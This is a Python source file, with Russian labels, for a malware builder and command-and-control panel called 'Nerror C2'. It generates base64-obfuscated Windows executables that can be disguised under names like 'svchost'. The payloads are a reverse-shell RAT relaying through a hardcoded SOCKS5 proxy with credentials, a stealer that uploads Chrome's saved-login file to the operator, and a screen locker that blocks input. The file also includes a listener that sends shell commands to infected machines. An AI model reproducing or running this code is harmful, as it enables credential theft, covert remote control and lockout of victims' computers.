import os
import sys
import base64
import subprocess
import socket
import threading
from PyQt6.QtWidgets import (QApplication, QMainWindow, QWidget, QVBoxLayout, QHBoxLayout,
                             QLabel, QLineEdit, QPushButton, QComboBox, QTabWidget,
                             QTextEdit, QListWidget, QMessageBox, QGraphicsOpacityEffect)
from PyQt6.QtCore import Qt, pyqtSignal, QPropertyAnimation, QEasingCurve

# --- СТИЛИ (HACKER TERMINAL) ---
STYLE = """
QMainWindow, QWidget {
    background-color: #000000;
    color: #00ff00;
    font-family: 'Consolas', 'Courier New', monospace;
    font-size: 14px;
}
QTabWidget::pane {
    border: 1px solid #00ff00;
    background-color: #050505;
}
QTabBar::tab {
    background: #000000;
    color: #008800;
    padding: 12px 25px;
    border: 1px solid #008800;
    font-size: 15px;
}
QTabBar::tab:selected {
    color: #00ff00;
    border-bottom: 2px solid #00ff00;
    background: #0a0a0a;
}
QLineEdit, QComboBox, QTextEdit, QListWidget {
    background-color: #050505;
    border: 1px solid #00ff00;
    color: #00ff00;
    padding: 8px;
    border-radius: 2px;
    selection-background-color: #00ff00;
    selection-color: #000000;
}
QPushButton {
    background-color: #000000;
    border: 1px solid #00ff00;
    color: #00ff00;
    padding: 12px;
    font-weight: bold;
    font-size: 15px;
    text-transform: uppercase;
    border-radius: 2px;
}
QPushButton:hover {
    background-color: #00ff00;
    color: #000000;
}
QPushButton:pressed {
    background-color: #008800;
    color: #ffffff;
}
QLabel {
    font-weight: bold;
    color: #00ff00;
    font-size: 15px;
}
"""

class NerrorAllInOne(QMainWindow):
    client_connected = pyqtSignal(str, socket.socket)

    def __init__(self):
        super().__init__()
        self.setWindowTitle("Nerror C2 // Root Access")
        self.resize(950, 650)
        self.setStyleSheet(STYLE)

        self.clients = {}
        self.selected_client = None

        self.tabs = QTabWidget()
        self.builder_tab = QWidget()
        self.server_tab = QWidget()

        self.init_builder_ui()
        self.init_server_ui()

        self.tabs.addTab(self.builder_tab, "[ ГЕНЕРАТОР ВИРУСОВ ]")
        self.tabs.addTab(self.server_tab, "[ ПАНЕЛЬ УПРАВЛЕНИЯ ]")
        self.tabs.currentChanged.connect(self.animate_tab_change)
        self.setCentralWidget(self.tabs)

    def animate_tab_change(self, index):
        # Анимация плавного появления вкладки
        current_widget = self.tabs.widget(index)
        effect = QGraphicsOpacityEffect(current_widget)
        current_widget.setGraphicsEffect(effect)
        self.anim = QPropertyAnimation(effect, b"opacity")
        self.anim.setDuration(300)
        self.anim.setStartValue(0)
        self.anim.setEndValue(1)
        self.anim.setEasingCurve(QEasingCurve.Type.InOutQuad)
        self.anim.start()

    def init_builder_ui(self):
        layout = QVBoxLayout()
        layout.setSpacing(15)

        title = QLabel(">> ГЕНЕРАТОР ВРЕДОНОСНОГО ПО (ROOT)")
        title.setAlignment(Qt.AlignmentFlag.AlignCenter)
        title.setStyleSheet("font-size: 22px; color: #00ff00; border: 1px solid #00ff00; padding: 15px;")
        layout.addWidget(title)

        self.name_entry = QLineEdit()
        self.name_entry.setPlaceholderText("Имя файла (например, svchost):")
        layout.addWidget(self.name_entry)

        self.os_combo = QComboBox()
        self.os_combo.addItems(["Windows", "Android"])
        layout.addWidget(self.os_combo)

        self.payload_combo = QComboBox()
        self.payload_combo.addItems(["RAT (Удаленный доступ)", "Stealer (Кража паролей)", "Winlocker (Блокировщик)"])
        layout.addWidget(self.payload_combo)

        self.ip_entry = QLineEdit()
        self.ip_entry.setPlaceholderText("IP-адрес вашего C2 сервера:")
        layout.addWidget(self.ip_entry)

        build_btn = QPushButton(">>> СОБРАТЬ ФАЙЛ <<<")
        build_btn.clicked.connect(self.build_payload)
        layout.addWidget(build_btn)

        layout.addStretch()
        self.builder_tab.setLayout(layout)

    def init_server_ui(self):
        layout = QHBoxLayout()
        layout.setSpacing(15)

        # Левая панель
        left_layout = QVBoxLayout()
        left_layout.addWidget(QLabel(">> АКТИВНЫЕ СЕССИИ:"))
        self.client_list = QListWidget()
        self.client_list.itemClicked.connect(self.select_client)
        left_layout.addWidget(self.client_list)
        layout.addLayout(left_layout, 1)

        # Правая панель
        right_layout = QVBoxLayout()
        right_layout.addWidget(QLabel(">> УДАЛЕННЫЙ ТЕРМИНАЛ:"))
        self.console = QTextEdit()
        self.console.setReadOnly(True)
        right_layout.addWidget(self.console)

        cmd_layout = QHBoxLayout()
        self.cmd_input = QLineEdit()
        self.cmd_input.setPlaceholderText("root@target:~#")
        self.cmd_input.returnPressed.connect(self.send_command)
        cmd_layout.addWidget(self.cmd_input)

        send_btn = QPushButton("ВЫПОЛНИТЬ")
        send_btn.clicked.connect(self.send_command)
        cmd_layout.addWidget(send_btn)
        right_layout.addLayout(cmd_layout)

        layout.addLayout(right_layout, 3)
        self.server_tab.setLayout(layout)

        threading.Thread(target=self.start_server, daemon=True).start()
        self.client_connected.connect(self.add_client)

    def build_payload(self):
        filename = self.name_entry.text() or "payload"
        target_os = self.os_combo.currentText()
        payload_type = self.payload_combo.currentText()
        ip = self.ip_entry.text()

        if not ip:
            QMessageBox.warning(self, "ОШИБКА", "Введите IP!")
            return

        os.makedirs("build_temp", exist_ok=True)
        payload_file = "build_temp/payload.py"

        if "Windows" in target_os:
            if "Winlocker" in payload_type:
                code = self.get_winlocker()
            elif "Stealer" in payload_type:
                code = self.get_stealer(ip)
            else:
                code = self.get_rat(ip)

            encoded = base64.b64encode(code.encode('utf-8')).decode('utf-8')
            final_code = f"import base64\nexec(base64.b64decode('{encoded}').decode('utf-8'))\n"

            with open(payload_file, "w", encoding="utf-8") as f:
                f.write(final_code)

            QMessageBox.information(self, "СБОРКА", "Компилируем EXE, подождите...")

            try:
                cmd = f"py -m PyInstaller --onefile --noconsole --name {filename} {payload_file}"
                subprocess.run(cmd, shell=True, check=True)
                QMessageBox.information(self, "УСПЕХ", f"Файл {filename}.exe готов в папке dist!")
            except Exception as e:
                QMessageBox.critical(self, "ОШИБКА", f"Ошибка компиляции: {e}")
        else:
            QMessageBox.information(self, "ANDROID", "Сборка APK не поддерживается.")

    def get_winlocker(self):
        return """
import ctypes, tkinter as tk
ctypes.windll.user32.BlockInput(True)
root = tk.Tk()
root.attributes("-fullscreen", True)
root.configure(bg="black")
tk.Label(root, text="СИСТЕМА ЗАБЛОКИРОВАНА", fg="red", bg="black", font=("Consolas", 50, "bold")).pack(expand=True)
root.mainloop()
"""

    def get_stealer(self, ip):
        return f"""
import os, requests, base64
user = os.getenv("USERPROFILE")
login_data = os.path.join(user, "AppData", "Local", "Google", "Chrome", "User Data", "Default", "Login Data")
if os.path.exists(login_data):
    with open(login_data, "rb") as f:
        data = base64.b64encode(f.read()).decode()
    try:
        requests.post("http://{ip}/steal", data={{'cookies': data}})
    except: pass
"""

    def get_rat(self, ip):
        return f"""
import socket, subprocess, os, sys, time, socks
PROXY_IP = "176.53.141.25"
PROXY_PORT = 8000
PROXY_USER = "RH52Yn"
PROXY_PASS = "mZQrKo"
C2_IP = "{ip}"
C2_PORT = 4444

def connect():
    while True:
        try:
            s = socks.socksocket()
            s.set_proxy(socks.SOCKS5, PROXY_IP, PROXY_PORT, username=PROXY_USER, password=PROXY_PASS)
            s.connect((C2_IP, C2_PORT))
            while True:
                data = s.recv(1024).decode('utf-8')
                if not data: break
                if data.strip() == "uninstall":
                    bat = os.path.join(os.environ['TEMP'], "cleanup.bat")
                    with open(bat, "w") as f: f.write(f"@echo off\\nping 127.0.0.1 -n 3 > nul\\ndel /f /q {{sys.executable}}\\ndel %~f0")
                    subprocess.Popen(bat, shell=True); sys.exit()
                try:
                    out = subprocess.check_output(data, shell=True, stderr=subprocess.STDOUT, timeout=10)
                    s.send(out)
                except Exception as e:
                    s.send(str(e).encode())
        except Exception:
            time.sleep(5)

if __name__ == "__main__":
    if sys.platform == "win32":
        import ctypes
        ctypes.windll.user32.ShowWindow(ctypes.windll.kernel32.GetConsoleWindow(), 0)
    connect()
"""

    def start_server(self):
        server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        server.bind(("0.0.0.0", 4444))
        server.listen(5)
        self.console.append("[*] Ожидание подключений на порту 4444...")
        
        while True:
            client, addr = server.accept()
            self.client_connected.emit(str(addr[0]), client)

    def add_client(self, ip, client_socket):
        self.clients[ip] = client_socket
        self.client_list.addItem(ip)
        self.console.append(f"[+] Установлено соединение: {ip}")

    def select_client(self, item):
        self.selected_client = item.text()
        self.console.append(f"[*] Выбрана цель: {self.selected_client}")

    def send_command(self):
        if not self.selected_client:
            return
        cmd = self.cmd_input.text()
        self.cmd_input.clear()
        self.console.append(f"root@target:~# {cmd}")
        try:
            sock = self.clients[self.selected_client]
            sock.send(cmd.encode('utf-8'))
            response = sock.recv(4096).decode('utf-8', errors='ignore')
            self.console.append(response)
        except Exception as e:
            self.console.append(f"[!] Ошибка: {e}")

if __name__ == "__main__":
    app = QApplication(sys.argv)
    window = NerrorAllInOne()
    window.show()
    sys.exit(app.exec())
